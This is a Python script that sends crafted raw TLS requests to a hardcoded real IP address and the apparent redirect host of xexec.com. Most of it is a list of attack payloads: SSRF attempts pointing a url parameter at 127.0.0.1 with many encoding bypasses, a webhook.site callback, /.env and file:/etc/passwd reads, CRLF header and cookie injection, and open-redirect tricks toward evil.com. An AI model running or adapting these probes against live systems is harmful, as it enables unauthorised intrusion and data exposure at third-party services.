import socket, ssl

IP = '52.48.213.89'
RX = 'xexec-redirects.production.core.rg-cdn.net'

def raw(ip, sni, reqline, hosthdr, hdrs='', t=5.0, mx=2000):
    try:
        s = socket.create_connection((ip, 443), timeout=t); s.settimeout(t)
        cs = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT); cs.check_hostname = False; cs.verify_mode = ssl.CERT_NONE
        s = cs.wrap_socket(s, server_hostname=sni)
        data = ('%s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\n%sConnection: close\r\n\r\n' % (reqline, hosthdr, hdrs))
        s.sendall(data.encode('latin1'))
        d = b''
        while len(d) < mx:
            try: x = s.recv(4096)
            except Exception: break
            if not x: break
            d += x
        s.close()
        head, _, body = d.partition(b'\r\n\r\n')
        return head.decode('latin1', 'replace'), body
    except Exception as e:
        return 'ERR %s' % type(e).__name__, b''

def show(label, head, body, maxh=400):
    lines = head.split('\r\n')
    hd = {}
    for l in lines[1:]:
        if ':' in l:
            k, v = l.split(':', 1); hd[k.strip().lower()] = v.strip()
    print(label, '|', lines[0][:40], '| srv=' + hd.get('server', '')[:20], 'len=%d' % len(body),
          'loc=' + hd.get('location', '')[:70])
    if maxh:
        print('   ALLHDR', sorted(hd.keys()))

print('== HEADERS of 403s and 500s')
h, b = raw(IP, RX, 'GET /', RX); show('A rx /', h, b)
h, b = raw(IP, RX, 'GET /.env', RX); show('B rx /.env', h, b)
h, b = raw(IP, 'localhost', 'GET /', 'localhost'); show('C localhost /', h, b)
h, b = raw(IP, 'xexec.com', 'GET /?url=http://127.0.0.1/', 'xexec.com'); show('D xexec ?url=http', h, b)
h, b = raw(IP, RX, 'GET /?url=http://127.0.0.1/', RX); show('E rx ?url=http', h, b)
h, b = raw(IP, RX, 'GET /?url=https://127.0.0.1/', RX); show('F rx ?url=https', h, b)

print('== BYPASS variants (rx host)')
VS = ['/?url=HTTP://127.0.0.1/', '/?url=h%74tp://127.0.0.1/', '/?url=http%3A%2F%2F127.0.0.1%2F',
      '/?url=http:%2f%2f127.0.0.1/', '/?url=http:/%2f127.0.0.1/', '/?url=//127.0.0.1/',
      '/?url=https://127.0.0.1/', '/?url=https%3A%2F%2F127.0.0.1%2F', '/?url=http%253A%252F%252F127.0.0.1%2F',
      '/?url=%68ttp://127.0.0.1/', '/?url=%20http://127.0.0.1/', '/?x=abc://def', '/?x=ftp://1.2.3.4/',
      '/?x=ws://1.2.3.4/', '/?x=file:/etc/passwd', '/?x=data:text/html,hi', '/?url=http:\\\\127.0.0.1\\',
      '/?url=HTTP%3A//127.0.0.1/', '/?url=htt%70s://127.0.0.1/', '/?url=https://webhook.site/1288e1ce-ace9-4337-b505-42cd08716153?t=ub1']
for v in VS:
    h, b = raw(IP, RX, 'GET ' + v, RX)
    print('V', v[:52], '=>', h.split('\r\n')[0][:26], 'len=%d' % len(b))

print('== CRLF / path tricks (xexec.com host)')
for p in ['/%0d%0aX-Inj:1', '/foo%0d%0aLocation:%20https://evil.com', '/%0aSet-Cookie:a=b',
          '/..%2f..%2fevil.com', '/%5c%5cevil.com', '/\\evil.com', '/%09/evil.com',
          '/?a=%0d%0aX-Inj:1']:
    h, b = raw(IP, 'xexec.com', 'GET ' + p, 'xexec.com')
    print('P', p[:40], '=>', h.split('\r\n')[0][:26], '|', repr(h[:200])[:170])

print('== absolute-form request line')
h, b = raw(IP, 'xexec.com', 'GET http://evil.com/xyz', 'xexec.com')
print('AF1', h.split('\r\n')[0][:30], '|', h[:180].replace('\r\n', '|'))
h, b = raw(IP, 'xexec.com', 'GET https://xexec.com/abc', 'xexec.com')
print('AF2', h.split('\r\n')[0][:30], '|', h[:180].replace('\r\n', '|'))
print('DONE')
